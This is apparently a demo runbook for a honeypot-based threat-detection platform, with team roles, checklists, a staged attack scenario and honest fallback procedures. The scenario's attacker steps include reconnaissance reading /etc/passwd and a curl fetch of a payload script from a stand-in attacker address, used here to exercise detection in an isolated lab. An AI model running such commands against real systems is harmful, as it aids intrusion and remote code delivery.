# Demo runbook

**Architecture:** [§16](../PHANTOM_Complete_Architecture.md#16-demo-scenario) · **Spoken script:** [pitch-script.md](../pitch-script.md)

## Roles

| Role | Person |
|---|---|
| Laptop driver (PHANTOM UI) | Amirtha |
| Attacker terminal | Kesivarshni |
| Speakers | As in the pitch script |
| Backup: restart services, watch logs | Dharshan |

## Day before

- [ ] Full dress rehearsal on the demo hardware, timed against the pitch script.
- [ ] All [isolation tests](testing.md#isolation-tests) pass and are recorded.
- [ ] Benchmark results filled in ([benchmark plan](../pitch-script.md#benchmark-plan)).
- [ ] Cut pitch sections for any component that isn't working.
- [ ] Record a fallback screen capture of a full run. Label it "Recorded run" on screen if it is ever used.

## 30 minutes before

- [ ] Reset the lab to its baseline.
- [ ] Start services in the [deployment order](deployment.md#startup-order); honeypot last.
- [ ] Every sensor shows healthy on the operations dashboard.
- [ ] Attacker terminal open on the simulator, logged out of the decoy.
- [ ] Browser zoom set so the back of the room can read the UI.

## Scenario

| Step | Attacker terminal (Kesivarshni) | PHANTOM UI (Amirtha) |
|---:|---|---|
| 1 | `ssh deploy@<decoy addr> -p 2222` | Login in the timeline; Suricata and Zeek `Observed` records for the connection |
| 2 | `whoami`, `id`, `cat /etc/passwd \| head` | Commands as `Observed` events; BlackSpider detection (`Inferred`) and tactic prediction (`Predicted`, dashed) |
| 3 | `curl -m 5 http://198.51.100.7/payload.sh` | Network attempt, firewall block, and Suricata/Zeek records linked in the graph with method and confidence; Falco `runtime_alert` if shell spawned in non-honeypot container |
| 4 | — | MISP enrichment for `198.51.100.7`, labeled as secondary context only |
| 5 | — | Risk panel and confidence, shown separately with contributing rules |
| 6 | — | Policy triggers (`isolate-host` or `expose-decoy`); action verified by read-back and `osquery` (`PhantomSensorOsquery`); telemetry still flowing |
| 7 | — | Audit record for the action |
| 8 | — | "Open in Arkime" for the flow when `pcapRef` is present (`404` handled cleanly when absent) |

`198.51.100.7` is a documentation address; egress is blocked anyway, so no real traffic leaves the lab.

## Attacker Terminal & UI Coordination (Kesivarshni ↔ Amirtha)

1. **Baseline verification (T-10 min):** Amirtha confirms `/?view=dashboard` shows `osquery`, `falco`, `zeek`, `suricata`, `blackspider`, and `wazuh` health without unacknowledged errors; Kesivarshni confirms the attacker simulator has SSH connectivity to `<decoy addr>:2222` and zero access to admin port `22`.
2. **Stage cues:**
   - **Cue 1 (Initial access):** Kesivarshni runs `ssh deploy@<decoy addr> -p 2222`; Amirtha opens the auto-created investigation in `InvestigationWorkspace`, confirming `Observed` login + network flow nodes sit above the fold in the Evidence Graph.
   - **Cue 2 (Discovery & epistemic boundary):** Kesivarshni runs `whoami; id; cat /etc/passwd | head`; Amirtha clicks the `Predicted` node to highlight its dashed border and warning (`"Model output — not an observed fact."`) and compares it with `Observed` command provenance.
   - **Cue 3 (Blocked egress & runtime isolation):** Kesivarshni runs `curl -m 5 http://198.51.100.7/payload.sh`; Amirtha inspects the `CorrelatedWith` edge (`DestinationTimeWindow` or `SameCommand`), separate Risk vs. Confidence meters, and controller verification status.
   - **Cue 4 (Grounded report):** Amirtha opens `Reports` (`?view=reports`), backed by `GET /api/v1/reports`, showing separated Observed / Inferred / Predicted counts and exporting JSON or Markdown.

## If something fails on stage

- **A sensor is down:** say so, show its health status, and continue. Honest degraded evidence is part of the design.
- **Backend unavailable during rehearsal / UI fallback:** open `/?mocks=1` (explicitly labeled MSW mock transport) or `/?mode=preview` (explicitly labeled synthetic preview) rather than silently presenting offline data as live telemetry.
- **The pipeline stalls:** switch to the recorded run, labeled as recorded.
- **Never** present seeded or replayed data as live.

## After the demo

- [ ] Stop the honeypot first.
- [ ] Export the investigation report if needed.
- [ ] Reset the lab.
